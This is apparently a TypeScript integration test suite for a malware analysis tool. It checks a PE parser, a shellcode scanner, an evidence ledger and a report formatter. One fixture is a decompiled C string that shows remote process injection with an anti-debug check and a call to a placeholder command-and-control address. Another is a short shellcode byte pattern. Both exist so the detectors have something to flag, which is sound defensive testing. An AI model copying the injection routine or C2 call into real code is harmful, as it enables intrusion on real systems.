import { describe, it } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";

import {
  EvidenceLedger,
  computeShannonEntropy,
} from "../src/index.js";
import { scanShellcode } from "../src/engines/static/archiveAndScript.js";
import { analyzeDecompiledCode } from "../src/analysis/codeAnalyzer.js";
import { buildBinaryOverview } from "../src/analysis/binaryOverview.js";
import { formatAnalystReport } from "../src/analysis/reportFormatter.js";
import { listEngineStatuses } from "../src/bridges/engineManager.js";

function buildSyntheticPe32(): Buffer {
  const buf = Buffer.alloc(0x600, 0);
  buf.write("MZ", 0, "ascii");
  buf.writeUInt32LE(0x80, 0x3c);
  buf.write("PE\0\0", 0x80, "ascii");
  buf.writeUInt16LE(0x014c, 0x84);
  buf.writeUInt16LE(2, 0x86);
  buf.writeUInt32LE(0x65000000, 0x88);
  buf.writeUInt16LE(0xe0, 0x94);
  buf.writeUInt16LE(0x0102, 0x96);
  buf.writeUInt16LE(0x010b, 0x98);
  buf.writeUInt32LE(0x1000, 0xa8);
  buf.writeUInt32LE(0x00400000, 0xb4);
  buf.writeUInt32LE(0x1000, 0xb8);
  buf.writeUInt32LE(0x200, 0xbc);
  buf.writeUInt32LE(0x4000, 0xd0);
  buf.writeUInt32LE(0x200, 0xd4);
  buf.writeUInt16LE(3, 0xdc);
  buf.writeUInt32LE(16, 0xf4);
  buf.write(".text\0\0\0", 0x178, "ascii");
  buf.writeUInt32LE(0x100, 0x180);
  buf.writeUInt32LE(0x1000, 0x184);
  buf.writeUInt32LE(0x200, 0x188);
  buf.writeUInt32LE(0x200, 0x18c);
  buf.writeUInt32LE(0x60000020, 0x19c);
  buf.write(".rwxsec\0", 0x1a0, "ascii");
  buf.writeUInt32LE(0x200, 0x1a8);
  buf.writeUInt32LE(0x2000, 0x1ac);
  buf.writeUInt32LE(0x200, 0x1b0);
  buf.writeUInt32LE(0x400, 0x1b4);
  buf.writeUInt32LE(0xe0000020, 0x1c4);
  buf.write("SyntheticBenignTextSection", 0x200, "ascii");
  for (let i = 0; i < 0x200; i++) {
    buf[0x400 + i] = (i * 73 + 19) & 0xff;
  }
  return buf;
}

describe("Malware Analysis Anything (MAA) — Integration Suite", () => {
  it("analyzes synthetic decompiled C code for injection and C2 routines", () => {
    const decompiledC = `
      void __stdcall inject_payload(DWORD pid, void* shellcode, SIZE_T sz) {
        if (IsDebuggerPresent()) return;
        HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        LPVOID mem = VirtualAllocEx(hProc, NULL, sz, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
        WriteProcessMemory(hProc, mem, shellcode, sz, NULL);
        CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
        InternetOpenUrlA(NULL, "http://198.51.100.77/cmd", NULL, 0, 0, 0);
      }
    `;

    const codeRes = analyzeDecompiledCode(decompiledC, "c");
    assert.equal(codeRes.language, "c");
    assert.ok(codeRes.findings.length >= 2);
    assert.ok(codeRes.riskScore > 0);
    assert.ok(codeRes.suspiciousCalls.some((c) => /VirtualAllocEx/i.test(c)));
  });

  it("detects synthetic shellcode NOP sled + PEB resolution and tracks EvidenceLedger", async () => {
    const sc = Buffer.from([
      0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x64, 0xa1, 0x30, 0x00, 0x00, 0x00, // mov eax, fs:[0x30]
    ]);
    const findings = scanShellcode(sc);
    assert.ok(findings.length >= 1);

    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), "maa-test-"));
    try {
      const tmpPe = path.join(tmpDir, "synthetic.exe");
      const peBuf = buildSyntheticPe32();
      await fs.writeFile(tmpPe, peBuf);

      const ledger = new EvidenceLedger();
      const session = ledger.createSession(tmpPe, "pe32", peBuf);
      const rec = ledger.recordEvidence({
        sample_id: session.session_id,
        parent_evidence_id: session.root_evidence_id,
        kind: "shellcode",
        epistemic_tier: "inferred",
        source: "test_suite",
        summary: "Synthetic PEB shellcode pattern",
        observed: { offset: 8, pattern: "fs:[0x30]" },
        inferred: { meaning: "PEB resolution heuristic" },
        confidence: 0.9,
      });
      assert.ok(rec.evidence_id.startsWith("ev_"));
      assert.equal(ledger.listEvidenceForSample(session.session_id).length, 2);

      const overview = await buildBinaryOverview(tmpPe, { skipBackendDiscovery: true });
      assert.equal(overview.format, "pe32");
      assert.ok(overview.hashes.sha256.length === 64);
      assert.ok(overview.sections.length >= 2);
      assert.ok(computeShannonEntropy(peBuf) > 0);
      assert.equal((overview as unknown as Record<string, unknown>).verdict, undefined);
      assert.equal((overview as unknown as Record<string, unknown>).threatScore, undefined);

      const report = formatAnalystReport({
        sampleName: "synthetic.exe",
        sha256: overview.hashes.sha256,
        format: overview.format,
        conclusion: "Synthetic test PE with no malicious code paths.",
        codeFindings: [
          {
            functionName: "sub_0",
            address: "0x00401000",
            behavior: "Reads fs:[0x30] in synthetic test fixture.",
            summary: "Synthetic PEB shellcode pattern",
          },
        ],
      });
      assert.ok(report.includes("synthetic.exe"));
      assert.ok(report.includes("0x00401000"));
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  });

  it("discovers engines with built-in universal engine always available", () => {
    const statuses = listEngineStatuses();
    assert.ok(Array.isArray(statuses));
    assert.ok(
      statuses.some((e) => e.name.includes("Built-in") && e.available),
      "Built-in universal engine must always be available"
    );
  });
});
